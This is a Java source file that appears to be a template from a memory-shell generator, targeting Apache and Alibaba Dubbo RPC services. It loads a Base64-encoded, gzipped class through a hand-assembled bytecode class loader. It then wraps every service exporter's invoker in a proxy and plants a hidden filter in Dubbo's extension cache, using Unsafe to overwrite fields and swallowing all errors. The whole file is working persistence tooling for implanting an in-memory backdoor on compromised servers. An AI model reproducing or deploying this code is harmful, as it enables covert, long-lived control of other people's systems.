package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.lang.invoke.MethodHandles;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboFilterInjector implements InvocationHandler {

    private static final String[] PROTOCOL_CLASSES = new String[]{
            "org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "org.apache.dubbo.rpc.protocol.injvm.InjvmProtocol",
            "org.apache.dubbo.rpc.protocol.tri.TripleProtocol",
            "com.alibaba.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "com.alibaba.dubbo.rpc.protocol.injvm.InjvmProtocol"
    };

    private static final String[] INVOKER_INTERFACES = new String[]{
            "org.apache.dubbo.rpc.Invoker",
            "com.alibaba.dubbo.rpc.Invoker"
    };

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private Class<?> invokerInterface;
    private Method invokeMethod;
    private Object delegateInvoker;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public DubboFilterInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] dubbo filter ready" : "[-] no active dubbo exporter or extension loader found";
        } catch (Throwable t) {
            msg = "[-] dubbo filter inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private DubboFilterInjector(Object shell, Class<?> invokerInterface, Method invokeMethod, Object delegateInvoker) {
        this.shell = shell;
        this.invokerInterface = invokerInterface;
        this.invokeMethod = invokeMethod;
        this.delegateInvoker = delegateInvoker;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "DubboFilterProxy[" + getClassName() + "]";
        }
        if ("invoke".equals(name)) {
            if (args != null && args.length == 1 && delegateInvoker != null) {
                Object invocation = args[0];
                Object[] resultHolder = new Object[1];
                if (shell != null && shell.equals(new Object[]{"dubbo", delegateInvoker, invocation, resultHolder})
                        && resultHolder[0] != null) {
                    return resultHolder[0];
                }
                return forwardInvoke(method, delegateInvoker, args);
            }
            if (args != null && args.length == 2) {
                Object invoker = args[0];
                Object invocation = args[1];
                Object[] resultHolder = new Object[1];
                if (shell != null && shell.equals(new Object[]{"dubbo", invoker, invocation, resultHolder})
                        && resultHolder[0] != null) {
                    return resultHolder[0];
                }
                Method m = invoker.getClass().getMethod("invoke", new Class[]{method.getParameterTypes()[1]});
                return forwardInvoke(m, invoker, new Object[]{invocation});
            }
        }
        if (delegateInvoker != null) {
            return forwardInvoke(method, delegateInvoker, args);
        }
        return null;
    }

    private static Object forwardInvoke(Method method, Object target, Object[] args) throws Throwable {
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException e) {
            throw e.getTargetException();
        }
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findDubboClassLoader();
        if (cl == null) {
            return false;
        }
        Object shellInstance = loadShell(cl);
        boolean wrappedAny = false;
        Set<Object> visited = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());

        List<Object> protocols = collectProtocols(cl);
        for (int i = 0; i < protocols.size(); i++) {
            Object protocol = protocols.get(i);
            if (protocol == null || !visited.add(protocol)) {
                continue;
            }
            wrappedAny |= wrapProtocolExporters(protocol, cl, shellInstance);
        }

        wrappedAny |= registerFilterExtension(cl, shellInstance);
        return wrappedAny;
    }

    private ClassLoader findDubboClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasDubboClasses(ctx)) {
            return ctx;
        }
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            ClassLoader tcl = t.getContextClassLoader();
            if (hasDubboClasses(tcl)) {
                return tcl;
            }
            ClassLoader ccl = t.getClass().getClassLoader();
            if (hasDubboClasses(ccl)) {
                return ccl;
            }
        }
        ClassLoader self = getClass().getClassLoader();
        if (hasDubboClasses(self)) {
            return self;
        }
        return null;
    }

    private static boolean hasDubboClasses(ClassLoader cl) {
        if (cl == null) return false;
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class.forName(INVOKER_INTERFACES[i], false, cl);
                return true;
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            clazz = defineInChildLoader(cl, getClassName(), raw);
        }
        return clazz.newInstance();
    }

    private static int loaderSequence;

    private static synchronized Class<?> defineInChildLoader(ClassLoader target, String name, byte[] bytes) throws Exception {
        String ownerName = DubboFilterInjector.class.getName();
        String helperName = ownerName + "$__Loader" + (++loaderSequence);
        byte[] helperBytes = buildDefineClassHelper(helperName.replace('.', '/'));
        Class<?> helperClass = defineHelperClass(helperName, helperBytes);
        Object loader = helperClass.getConstructor(new Class[]{ClassLoader.class}).newInstance(new Object[]{target});
        return (Class<?>) helperClass.getMethod("d", new Class[]{String.class, byte[].class})
                .invoke(loader, new Object[]{name, bytes});
    }

    private static Class<?> defineHelperClass(String name, byte[] bytes) throws Exception {
        ClassLoader ownerLoader = DubboFilterInjector.class.getClassLoader();
        try {
            Class<?> lookupType = Class.forName("java.lang.invoke.MethodHandles$Lookup");
            Method define = lookupType.getMethod("defineClass", new Class[]{byte[].class});
            return (Class<?>) define.invoke(MethodHandles.lookup(), new Object[]{bytes});
        } catch (ClassNotFoundException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (NoSuchMethodException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                return Class.forName(name, false, ownerLoader);
            }
            throw asException(cause);
        }
    }

    private static Class<?> defineOnJava8(ClassLoader ownerLoader, String name, byte[] bytes) throws Exception {
        String spec = System.getProperty("java.specification.version", "");
        if (!"1.8".equals(spec)) {
            throw new IllegalStateException("MethodHandles.Lookup#defineClass is unavailable on Java " + spec);
        }
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(ownerLoader, new Object[]{name, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static byte[] buildDefineClassHelper(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(52);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null);
        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "java/lang/ClassLoader");
        int uInit = addUtf8(cp, "<init>");
        int uInitDesc = addUtf8(cp, "(Ljava/lang/ClassLoader;)V");
        int nSuperInit = addNameAndType(cp, uInit, uInitDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int uDefine = addUtf8(cp, "d");
        int uDefineDesc = addUtf8(cp, "(Ljava/lang/String;[B)Ljava/lang/Class;");
        int uParentDefine = addUtf8(cp, "defineClass");
        int uParentDefineDesc = addUtf8(cp, "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        int nParentDefine = addNameAndType(cp, uParentDefine, uParentDefineDesc);
        int mParentDefine = addMethodref(cp, cSuper, nParentDefine);
        int uCode = addUtf8(cp, "Code");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }
        dos.writeShort(0x0021);
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0);
        dos.writeShort(0);
        dos.writeShort(2);
        writeSimpleMethod(dos, uInit, uInitDesc, uCode, 2, 2, new byte[]{
                0x2a,
                0x2b,
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit,
                (byte) 0xb1
        });
        writeSimpleMethod(dos, uDefine, uDefineDesc, uCode, 5, 3, new byte[]{
                0x2a,
                0x2b,
                0x2c,
                0x03,
                0x2c,
                (byte) 0xbe,
                (byte) 0xb7, (byte) (mParentDefine >> 8), (byte) mParentDefine,
                (byte) 0xb0
        });
        dos.writeShort(0);
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1);
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0);
        dos.writeShort(0);
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private List<Object> collectProtocols(ClassLoader cl) {
        List<Object> protocols = new ArrayList<Object>();
        for (int i = 0; i < PROTOCOL_CLASSES.length; i++) {
            try {
                Class<?> protoCls = Class.forName(PROTOCOL_CLASSES[i], false, cl);
                Method[] methods = protoCls.getDeclaredMethods();
                for (int m = 0; m < methods.length; m++) {
                    Method method = methods[m];
                    if (Modifier.isStatic(method.getModifiers()) && method.getParameterTypes().length == 0
                            && protoCls.isAssignableFrom(method.getReturnType())) {
                        method.setAccessible(true);
                        Object instance = method.invoke(null, new Object[0]);
                        if (instance != null) {
                            protocols.add(instance);
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }

        collectFromExtensionLoaders(cl, protocols);
        return protocols;
    }

    private void collectFromExtensionLoaders(ClassLoader cl, List<Object> protocols) {
        String[] loaderNames = new String[]{
                "org.apache.dubbo.common.extension.ExtensionLoader",
                "com.alibaba.dubbo.common.extension.ExtensionLoader"
        };
        String[] protoIfaces = new String[]{
                "org.apache.dubbo.rpc.Protocol",
                "com.alibaba.dubbo.rpc.Protocol"
        };
        for (int i = 0; i < loaderNames.length; i++) {
            try {
                Class<?> loaderCls = Class.forName(loaderNames[i], false, cl);
                Class<?> protoIface = Class.forName(protoIfaces[i], false, cl);
                collectProtocolFromLoader(loaderCls, protoIface, protocols);
                collectFromAllScopeModels(cl, loaderCls, protoIface, protocols);
            } catch (Throwable ignored) {
            }
        }
    }

    private void collectProtocolFromLoader(Class<?> loaderCls, Class<?> protoIface, List<Object> protocols) {
        try {
            Method getLoader = loaderCls.getMethod("getExtensionLoader", new Class[]{Class.class});
            Object loader = getLoader.invoke(null, new Object[]{protoIface});
            extractProtocolsFromExtensionLoader(loader, protocols);
        } catch (Throwable ignored) {
        }
    }

    private void collectFromAllScopeModels(ClassLoader cl, Class<?> loaderCls, Class<?> protoIface, List<Object> protocols) {
        try {
            List<Object> models = collectFrameworkModels(cl);
            for (int i = 0; i < models.size(); i++) {
                try {
                    Method getExt = models.get(i).getClass().getMethod("getExtensionLoader", new Class[]{Class.class});
                    Object loader = getExt.invoke(models.get(i), new Object[]{protoIface});
                    extractProtocolsFromExtensionLoader(loader, protocols);
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private static List<Object> collectFrameworkModels(ClassLoader cl) {
        List<Object> models = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        try {
            Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Object fwList = fwCls.getMethod("getAllInstances", new Class[0]).invoke(null, new Object[0]);
            if (fwList instanceof Collection) {
                Iterator<?> it = ((Collection<?>) fwList).iterator();
                while (it.hasNext()) {
                    collectScopeTree(it.next(), models, seen);
                }
            }
            Class<?> appCls = Class.forName("org.apache.dubbo.rpc.model.ApplicationModel", false, cl);
            Object app = appCls.getMethod("defaultModel", new Class[0]).invoke(null, new Object[0]);
            collectScopeTree(app, models, seen);
        } catch (Throwable ignored) {
        }
        return models;
    }

    private static void collectScopeTree(Object scope, List<Object> models, Set<Object> seen) {
        if (scope == null || !seen.add(scope)) return;
        models.add(scope);
        collectNestedScopes(invokeOptional(scope, "getAllApplicationModels"), models, seen);
        collectNestedScopes(invokeOptional(scope, "getApplicationModels"), models, seen);
        collectNestedScopes(invokeOptional(scope, "getModuleModels"), models, seen);
        collectScopeTree(invokeOptional(scope, "getDefaultModule"), models, seen);
        collectScopeTree(invokeOptional(scope, "getInternalModule"), models, seen);
        collectScopeTree(invokeOptional(scope, "getInternalApplicationModel"), models, seen);
    }

    private static void collectNestedScopes(Object scopes, List<Object> models, Set<Object> seen) {
        if (!(scopes instanceof Collection)) return;
        Iterator<?> it = ((Collection<?>) scopes).iterator();
        while (it.hasNext()) {
            collectScopeTree(it.next(), models, seen);
        }
    }

    private static Object invokeOptional(Object target, String name) {
        if (target == null) return null;
        try {
            return target.getClass().getMethod(name, new Class[0]).invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private void extractProtocolsFromExtensionLoader(Object loader, List<Object> protocols) {
        if (loader == null) return;
        try {
            Object cached = getFieldValue(loader, "cachedInstances");
            if (cached instanceof Map) {
                Iterator<?> it = ((Map<?, ?>) cached).values().iterator();
                while (it.hasNext()) {
                    Object holder = it.next();
                    Object val = getFieldValue(holder, "value");
                    if (val != null) {
                        protocols.add(val);
                    }
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private boolean wrapProtocolExporters(Object protocol, ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        Object exportersObj = getFieldValue(protocol, "exporterMap");
        Collection<?> exporters = null;
        if (exportersObj instanceof Map) {
            exporters = ((Map<?, ?>) exportersObj).values();
        } else {
            try {
                Method getExporters = protocol.getClass().getMethod("getExporters", new Class[0]);
                Object res = getExporters.invoke(protocol, new Object[0]);
                if (res instanceof Collection) {
                    exporters = (Collection<?>) res;
                }
            } catch (Throwable ignored) {
            }
        }
        if (exporters == null) {
            return false;
        }
        Iterator<?> it = exporters.iterator();
        while (it.hasNext()) {
            Object exporter = it.next();
            if (exporter == null) continue;
            if (wrapExporterInvoker(exporter, cl, shellInstance)) {
                wrapped = true;
            }
        }
        return wrapped;
    }

    private boolean wrapExporterInvoker(Object exporter, ClassLoader cl, Object shellInstance) {
        try {
            Field invokerField = findField(exporter.getClass(), "invoker");
            if (invokerField == null) {
                Object inner = getFieldValue(exporter, "exporter");
                if (inner != null && inner != exporter) {
                    return wrapExporterInvoker(inner, cl, shellInstance);
                }
                return false;
            }
            invokerField.setAccessible(true);
            Object currentInvoker = invokerField.get(exporter);
            if (currentInvoker == null) return false;
            if (Proxy.isProxyClass(currentInvoker.getClass())) {
                InvocationHandler ih = Proxy.getInvocationHandler(currentInvoker);
                if (ih instanceof DubboFilterInjector) {
                    return true;
                }
            }
            Class<?> invIface = resolveInvokerInterface(currentInvoker, cl);
            if (invIface == null) return false;
            Method invMethod = findInvokeMethod(invIface);
            DubboFilterInjector handler = new DubboFilterInjector(shellInstance, invIface, invMethod, currentInvoker);
            Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface}, handler);
            setFieldValue(exporter, invokerField, proxy);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private boolean registerFilterExtension(ClassLoader cl, Object shellInstance) {
        String[] loaderNames = new String[]{
                "org.apache.dubbo.common.extension.ExtensionLoader",
                "com.alibaba.dubbo.common.extension.ExtensionLoader"
        };
        String[] filterIfaces = new String[]{
                "org.apache.dubbo.rpc.Filter",
                "com.alibaba.dubbo.rpc.Filter"
        };
        String extName = sanitizeFilterName(getUrlPattern());
        boolean registered = false;
        for (int i = 0; i < loaderNames.length; i++) {
            try {
                Class<?> loaderCls = Class.forName(loaderNames[i], false, cl);
                Class<?> filterIface = Class.forName(filterIfaces[i], false, cl);
                Method getLoader = loaderCls.getMethod("getExtensionLoader", new Class[]{Class.class});
                Object loader = getLoader.invoke(null, new Object[]{filterIface});
                if (loader != null && injectIntoExtensionLoader(loader, filterIface, cl, shellInstance, extName)) {
                    registered = true;
                }
                List<Object> models = collectFrameworkModels(cl);
                for (int m = 0; m < models.size(); m++) {
                    try {
                        Object fwLoader = models.get(m).getClass().getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(models.get(m), new Object[]{filterIface});
                        if (fwLoader != null && injectIntoExtensionLoader(fwLoader, filterIface, cl, shellInstance, extName)) {
                            registered = true;
                        }
                    } catch (Throwable ignored) {
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    @SuppressWarnings({"unchecked", "rawtypes"})
    private boolean injectIntoExtensionLoader(Object loader, Class<?> filterIface, ClassLoader cl,
                                                Object shellInstance, String extName) {
        try {
            Object cachedInstances = getFieldValue(loader, "cachedInstances");
            if (!(cachedInstances instanceof Map)) return false;
            Map map = (Map) cachedInstances;
            Object holder = map.get(extName);
            if (holder == null) {
                Class<?> holderCls = Class.forName(
                        loader.getClass().getPackage().getName().replace("extension", "utils") + ".Holder", false, cl);
                holder = holderCls.newInstance();
                map.put(extName, holder);
            }
            Object filterProxy = Proxy.newProxyInstance(cl, new Class[]{filterIface},
                    new DubboFilterInjector(shellInstance, null, null, null));
            if (findField(holder.getClass(), "value") != null) {
                Method setMethod = holder.getClass().getMethod("set", new Class[]{Object.class});
                setMethod.invoke(holder, new Object[]{filterProxy});
            } else {
                map.put(extName, filterProxy);
            }
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static String sanitizeFilterName(String raw) {
        if (raw == null || raw.length() == 0 || "/*".equals(raw) || "{{urlPattern}}".equals(raw)) {
            return "nooneFilter";
        }
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        return s.length() == 0 ? "nooneFilter" : s;
    }

    private static Class<?> resolveInvokerInterface(Object invoker, ClassLoader cl) {
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class<?> c = Class.forName(INVOKER_INTERFACES[i], false, cl);
                if (c.isInstance(invoker)) {
                    return c;
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static Method findInvokeMethod(Class<?> invIface) {
        Method[] methods = invIface.getMethods();
        for (int i = 0; i < methods.length; i++) {
            if ("invoke".equals(methods[i].getName()) && methods[i].getParameterTypes().length == 1) {
                return methods[i];
            }
        }
        return null;
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        try {
            f.setAccessible(true);
            f.set(target, val);
            return;
        } catch (Throwable ignored) {
        }
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (Modifier.isStatic(f.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class}).invoke(unsafe, new Object[]{f});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        }
        unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset), val});
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
